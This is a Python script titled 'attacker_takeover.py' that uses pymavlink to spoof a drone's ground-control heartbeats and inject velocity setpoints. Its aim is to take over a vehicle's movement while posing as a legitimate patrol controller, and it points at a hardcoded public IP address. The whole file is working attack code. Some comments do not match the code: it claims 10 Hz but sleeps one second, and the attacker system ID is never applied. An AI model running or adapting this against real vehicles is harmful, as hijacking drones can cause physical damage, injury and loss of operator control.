#!/usr/bin/env python3
# attacker_takeover.py (modified)
# Attacker that mimics the legit patrol controller but with a different system ID.
# Sends velocity-only NED setpoints in a square pattern at 10 Hz and periodic heartbeats.

import time
from pymavlink import mavutil

def send_heartbeat(m):
    """Send a GCS-type heartbeat message."""
    m.mav.heartbeat_send(
        mavutil.mavlink.MAV_TYPE_GCS,
        mavutil.mavlink.MAV_AUTOPILOT_INVALID,
        0, 0, 0
    )

def send_ned_velocity_once(m, vx, vy, vz):
    """Send a single NED velocity command (velocity only)."""
    mask = 0b0000111111000111  # ignore everything except velocity
    m.mav.set_position_target_local_ned_send(
        0,  # time_boot_ms (not used)
        m.target_system,
        m.target_component,
        mavutil.mavlink.MAV_FRAME_LOCAL_NED,
        mask,
        0, 0, 0,          # position (ignored)
        vx, vy, vz,       # velocity (m/s)
        0, 0, 0,          # acceleration (ignored)
        0, 0              # yaw, yaw_rate (ignored)
    )

def patrol_loop(m, speed, leg_seconds, hb_interval):
    """Main patrol logic — moves in a continuous square (10 Hz velocity setpoints)."""
    legs = [
        (speed, 0, 0),   # forward (north)
        (0, speed, 0),   # right (east)
        (-speed, 0, 0),  # backward (south)
        (0, -speed, 0)   # left (west)
    ]

    leg = 0
    next_hb = time.time() + hb_interval
    print("[attacker] Starting patrol mimic. CTRL+C to stop.")

    try:
        while True:
            now = time.time()
            # Send heartbeat periodically
            if now >= next_hb:
                send_heartbeat(m)
                next_hb = now + hb_interval

            # Current leg movement
            vx, vy, vz = legs[leg]
            t_end = time.time() + leg_seconds

            # Send velocity setpoints at 10 Hz (same as legit controller)
            while time.time() < t_end:
                send_ned_velocity_once(m, vx, vy, vz)
                time.sleep(1.0)

            # Next leg in the square
            leg = (leg + 1) % len(legs)

    except KeyboardInterrupt:
        print("\n[attacker] Stopped by user.")
        # send zero velocity to leave a clean log/state
        send_ned_velocity_once(m, 0, 0, 0)

def main():
    # 🔧 Hardcoded configuration (mimics legit but different system id)
    # conn_str = "udpout:127.0.0.1:14550"  # connection (leave as you use in your network)
    conn_str = "udpout:35.154.74.132:14550"  # connection (leave as you use in your network)
    attacker_sysid = 50                  # different system id for the attacker
    speed = 2.0                          # m/s (same patrol speed as legit)
    leg_seconds = 6.0                    # seconds per leg (same duration)
    hb_interval = 2.0                    # seconds between heartbeats (same as legit)

    print(f"[attacker] Connecting to {conn_str} (sysid={attacker_sysid})...")
    m = mavutil.mavlink_connection(conn_str)
    time.sleep(0.2)

    # initial heartbeats (so the autopilot/relay sees this source early)
    for _ in range(2):
        send_heartbeat(m)
        time.sleep(0.1)

    patrol_loop(m, speed, leg_seconds, hb_interval)

if __name__ == "__main__":
    main()
